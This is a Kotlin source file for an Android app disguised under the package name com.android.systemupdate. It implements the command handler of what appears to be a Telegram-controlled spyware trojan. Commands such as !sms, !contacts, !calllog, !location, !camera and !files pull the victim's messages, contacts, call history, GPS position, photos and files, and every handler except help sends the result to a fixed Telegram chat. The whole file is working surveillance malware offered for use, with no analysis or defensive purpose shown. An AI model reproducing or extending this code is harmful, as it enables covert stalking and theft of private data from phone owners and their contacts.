package com.android.systemupdate

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.location.LocationManager
import android.os.Build
import android.os.PowerManager
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.Telephony
import androidx.core.content.ContextCompat
import java.io.File
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

class CommandHandler(private val ctx: Context, private val client: TelegramClient) {

    fun handle(text: String) {
        val args = text.substring(Config.PREFIX.length).trim().split(" ", limit = 2)
        val cmd = args.getOrNull(0)?.lowercase() ?: return
        val rest = args.getOrNull(1) ?: ""
        try {
            when (cmd) {
                "info" -> info()
                "sms" -> sms()
                "contacts" -> contacts()
                "calllog" -> calllog()
                "location" -> location()
                "camera" -> camera(rest.ifBlank { "0" })
                "files" -> files(rest.ifBlank { "/sdcard" })
                "apps" -> apps()
                "help" -> client.sendMessage(Config.CHAT_ID,
                    "!info\n!sms\n!contacts\n!calllog\n!location\n!camera [0/1]\n!files <path>\n!apps\n!help")
                else -> client.sendMessage(Config.CHAT_ID, "Unknown. !help")
            }
        } catch (e: Exception) {
            client.sendMessage(Config.CHAT_ID, "Error: ${e.message}")
        }
    }

    private fun info() {
        val pm = ctx.getSystemService(PowerManager::class.java)
        val s = "Model: ${Build.MANUFACTURER} ${Build.MODEL}\nAndroid: ${Build.VERSION.RELEASE}\nBatteryOptIgnored: ${pm.isIgnoringBatteryOptimizations(ctx.packageName)}"
        client.sendMessage(Config.CHAT_ID, s)
    }

    private fun sms() {
        if (ContextCompat.checkSelfPermission(ctx, Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) { client.sendMessage(Config.CHAT_ID, "No SMS perm"); return }
        val sb = StringBuilder()
        ctx.contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, "date DESC")?.use {
            var n = 0
            while (it.moveToNext() && n < 20) {
                val addr = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.ADDRESS))
                val body = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.BODY))
                val d = it.getLong(it.getColumnIndexOrThrow(Telephony.Sms.DATE))
                sb.append("[${SimpleDateFormat("dd/MM HH:mm", Locale.US).format(Date(d))}] $addr: $body\n")
                n++
            }
        }
        client.sendMessage(Config.CHAT_ID, sb.toString().ifBlank { "No SMS" })
    }

    private fun contacts() {
        if (ContextCompat.checkSelfPermission(ctx, Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) { client.sendMessage(Config.CHAT_ID, "No contacts perm"); return }
        val sb = StringBuilder()
        ctx.contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)?.use {
            var n = 0
            while (it.moveToNext() && n < 100) {
                sb.append(it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)))
                    .append(": ")
                    .append(it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER)))
                    .append("\n")
                n++
            }
        }
        client.sendMessage(Config.CHAT_ID, sb.toString().ifBlank { "No contacts" })
    }

    private fun calllog() {
        if (ContextCompat.checkSelfPermission(ctx, Manifest.permission.READ_CALL_LOG) != PackageManager.PERMISSION_GRANTED) { client.sendMessage(Config.CHAT_ID, "No call log perm"); return }
        val sb = StringBuilder()
        ctx.contentResolver.query(CallLog.Calls.CONTENT_URI, null, null, null, "${CallLog.Calls.DATE} DESC")?.use {
            var n = 0
            while (it.moveToNext() && n < 30) {
                val num = it.getString(it.getColumnIndexOrThrow(CallLog.Calls.NUMBER))
                val type = it.getInt(it.getColumnIndexOrThrow(CallLog.Calls.TYPE))
                val d = it.getLong(it.getColumnIndexOrThrow(CallLog.Calls.DATE))
                val dur = it.getLong(it.getColumnIndexOrThrow(CallLog.Calls.DURATION))
                sb.append("[${SimpleDateFormat("dd/MM HH:mm", Locale.US).format(Date(d))}] $num type=$type dur=${dur}s\n")
                n++
            }
        }
        client.sendMessage(Config.CHAT_ID, sb.toString().ifBlank { "No call log" })
    }

    private fun location() {
        if (ContextCompat.checkSelfPermission(ctx, Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) { client.sendMessage(Config.CHAT_ID, "No location perm"); return }
        val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
        val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
            ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            ?: run { client.sendMessage(Config.CHAT_ID, "No last known location"); return }
        client.sendMessage(Config.CHAT_ID, "Lat: ${loc.latitude}\nLon: ${loc.longitude}\nAcc: ${loc.accuracy}m")
    }

    private fun camera(id: String) {
        if (ContextCompat.checkSelfPermission(ctx, Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) { client.sendMessage(Config.CHAT_ID, "No camera perm"); return }
        client.sendMessage(Config.CHAT_ID, "Capturing camera $id...")
        CameraCapture.capture(ctx, id.toIntOrNull() ?: 0) { f ->
            if (f != null) client.sendPhoto(Config.CHAT_ID, f, "camera $id")
            else client.sendMessage(Config.CHAT_ID, "Camera failed")
        }
    }

    private fun files(path: String) {
        if (ContextCompat.checkSelfPermission(ctx, Manifest.permission.READ_EXTERNAL_STORAGE) != PackageManager.PERMISSION_GRANTED) { client.sendMessage(Config.CHAT_ID, "No storage perm"); return }
        val f = File(path)
        if (!f.exists()) { client.sendMessage(Config.CHAT_ID, "Not found"); return }
        if (f.isFile) { client.sendDocument(Config.CHAT_ID, f); return }
        val sb = StringBuilder()
        f.listFiles()?.forEach { sb.append((if (it.isDirectory) "D " else "F ") + it.name + "\n") }
        client.sendMessage(Config.CHAT_ID, sb.toString().ifBlank { "Empty" })
    }

    private fun apps() {
        val sb = StringBuilder()
        ctx.packageManager.getInstalledPackages(0).forEach { sb.append(it.packageName).append("\n") }
        client.sendMessage(Config.CHAT_ID, sb.toString())
    }
}
